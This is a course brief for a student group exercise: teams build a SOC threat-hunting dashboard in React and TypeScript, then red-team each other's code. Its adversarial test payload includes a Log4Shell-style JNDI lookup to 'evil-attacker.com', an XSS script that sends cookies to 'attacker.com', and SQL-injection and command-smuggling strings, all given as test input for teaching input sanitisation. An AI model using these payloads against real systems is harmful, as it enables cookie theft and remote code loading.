# DAY 4 ENTERPRISE GROUP CHALLENGE 04: ENTERPRISE SECURITY OPERATIONS CENTER (SOC) REAL-TIME THREAT HUNTER

**Target Domain:** Cybersecurity & Incident Response  
**Curriculum Alignment:** Day 4 Advanced Frontend Engineering (SJBIT / ParvaM)  
**Deliverable Directory:** `Day 4/group_challenges/GROUP_04_SOC_CYBERSECURITY.md`

---

## 1. ENTERPRISE SCENARIO & BUSINESS CONTEXT

A Fortune 500 corporate network suffers millions of automated probe attempts daily. The internal SOC must triage high-severity incident logs across distributed perimeter firewalls, active directories, VPN gateways, and cloud IAM endpoints.

Security analysts need a web cockpit that visualizes incoming threat events, clusters attacks by MITRE ATT&CK tactics (Initial Access, Lateral Movement, Exfiltration), tracks Mean Time to Detect (MTTD), and allows immediate containment action (IP blacklisting, Session termination).

Frontend requirements:
1. High-frequency live threat feed with severity indicators (Low, Medium, High, Critical).
2. MITRE ATT&CK categorization matrix and attack vector visualization.
3. One-click incident containment sandbox (Isolate Host, Revoke Token, Blacklist IP).
4. Forensic log detail drawer with syntax-highlighted raw packet payloads.

---

## 2. FOUR-MEMBER ACCOUNTABILITY MATRIX

| Member | Professional Title | Primary Architectural Responsibilities |
| :--- | :--- | :--- |
| **Member 1** | **Ingestion & Schema Architect** | TypeScript definitions for ThreatEvent, MitreTactic, SeverityLevel, and ContainmentAction. Strict validation of IPv4/IPv6, CIDR blocks, and event timestamps. |
| **Member 2** | **Core Logic / Engine Architect** | MITRE ATT&CK categorizer, threat score calculator, and interactive SOC incident console components in React. |
| **Member 3** | **Integration & Persistence Lead** | Simulated SIEM REST endpoints, containment action webhook dispatcher, and encrypted local incident store. |
| **Member 4** | **QA, Edge-Case & Red-Team Lead** | Adversarial testing: log injection (Log4Shell style ${jndi:...} strings), HTML/XSS injection in user agents, and high-frequency flood testing. |

### Specific Member Deliverables:

#### Member 1 – Ingestion & Schema Architect
- Define ThreatEvent interfaces in types.ts.
- Build IP and packet payload validator.
- Produce Golden, DDoS Surge, and Log Injection payloads.

#### Member 2 – Core Logic / Engine Architect
- Implement evaluateThreatSeverity(event: ThreatEvent): number.
- Create ThreatFeedTable and MitreMatrixGrid components.
- Manage active incident selection and quarantine state.

#### Member 3 – Integration & Persistence Lead
- Build simulated POST /api/v1/soc/contain endpoint.
- Implement audio beacon for Critical severity detections.
- Persist blocked IP blacklist in browser storage.

#### Member 4 – QA, Edge-Case & Red-Team Lead
- Write unit tests for severity scoring logic.
- Launch log injection and malformed IP attacks against partner.
- Ensure dark mode high-contrast compliance for SOC control rooms.

---

## 3. THREE MANDATORY TEST PAYLOADS

### A. Golden-Path Production Payload (Nominal Operational State)
```json
{
  "eventId": "SEC-EVT-9011",
  "timestamp": "2026-11-30T10:45:12Z",
  "sourceIp": "198.51.100.44",
  "destinationIp": "10.0.4.12",
  "protocol": "TCP",
  "port": 443,
  "severity": "HIGH",
  "mitreTactic": "TA0001_INITIAL_ACCESS",
  "attackSignature": "SQL_INJECTION_ATTEMPT",
  "rawPayload": "GET /api/v1/auth?user=admin%27-- HTTP/1.1",
  "actionTaken": "FLAGGED_FOR_TRIAGE"
}
```

### B. High-Volume / Emergency Surge Payload (Stress State)
```json
{
  "batchId": "DDOS_SYN_FLOOD_SURGE",
  "incident": "Distributed SYN flood on edge load balancer",
  "pps": 850000,
  "attackVectors": [
    {
      "ip": "45.33.32.156",
      "synCount": 120000
    },
    {
      "ip": "185.220.101.5",
      "synCount": 240000
    }
  ],
  "status": "MITIGATION_ACTIVE"
}
```

### C. Malformed / Adversarial Red-Team Attack Payload (Penetration State)
```json
{
  "eventId": "${jndi:ldap://evil-attacker.com/exploit}",
  "timestamp": "YESTERDAY_MIDNIGHT",
  "sourceIp": "999.999.999.999",
  "destinationIp": "localhost:drop_database()",
  "severity": "CRITICAL_SUPER_MEGA",
  "rawPayload": "<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script>"
}
```

---

## 4. DOMAIN ARCHITECTURE & DATA FLOW

```text
+---------------------+       +-----------------------+       +------------------------+
| SIEM / Firewall     | ----> | Ingestion & Schema    | ----> | Threat Scoring & MITRE |
| Syslog Stream       |       | Validator (Member 1)  |       | ATT&CK Engine (Memb 2) |
+---------------------+       +-----------------------+       +------------------------+
                                                                          |
                                                                          v
+---------------------+       +-----------------------+       +------------------------+
| Red-Team QA & Audit | <---- | SOC Analyst Cockpit   | <---- | Containment Webhook &  |
| Log Fuzz (Member 4) |       | & Matrix UI (Memb 2)  |       | IP Blacklist (Member 3)|
+---------------------+       +-----------------------+       +------------------------+
```

---

## 5. HOUR 1 – BUILD & DEPLOY PROTOCOL (60 MINUTES)

- Min 00-10: Define TypeScript schemas for security events.
- Min 10-25: Build threat evaluation engine and MITRE matrix mapper.
- Min 25-45: Construct live threat table, detail drawer, and containment triggers.
- Min 45-55: Test golden and flood payloads; verify containment actions.
- Min 55-60: Commit and release v1.0-soc for red-team testing.

---

## 6. HOUR 2 – RED-TEAM SWAP & PENETRATION PROTOCOL (60 MINUTES)

- Min 00-05: Swap codebase with red-team partner.
- Min 05-25: Execute log injection, script tags in payloads, and malformed IPs.
- Min 25-40: Defense team implements string sanitization and IP regex validation.
- Min 40-50: Retest and verify zero script execution.
- Min 50-60: Final debrief and scorecard.

### Attack Vectors for this Domain:
1. **Schema Hijacking:** Inject invalid types or missing required fields to test runtime error boundaries.
2. **Boundary Overflow:** Push numbers beyond physical reality (e.g., negative values, infinite loops).
3. **DOM & Script Injection:** Insert script tags and image error event handlers into user-supplied text.
4. **State Desynchronization:** Rapid-fire concurrent actions to induce race conditions.

---

## 7. 100-POINT EVALUATION RUBRIC

- **TypeScript Integrity & Schemas (20 pts):** Zero `any` types, rigorous interface definitions, runtime validation.
- **Core Engine & Business Logic (25 pts):** Correct algorithms, pure functions, state immutability.
- **UI Responsiveness & Accessibility (20 pts):** Clean enterprise layout, semantic HTML, WCAG AA compliance.
- **Defensive Resilience (20 pts):** Zero crashes under Red-Team adversarial payload injection.
- **Team Collaboration & Git Discipline (15 pts):** Clear commits, well-defined pull requests, member matrix adherence.
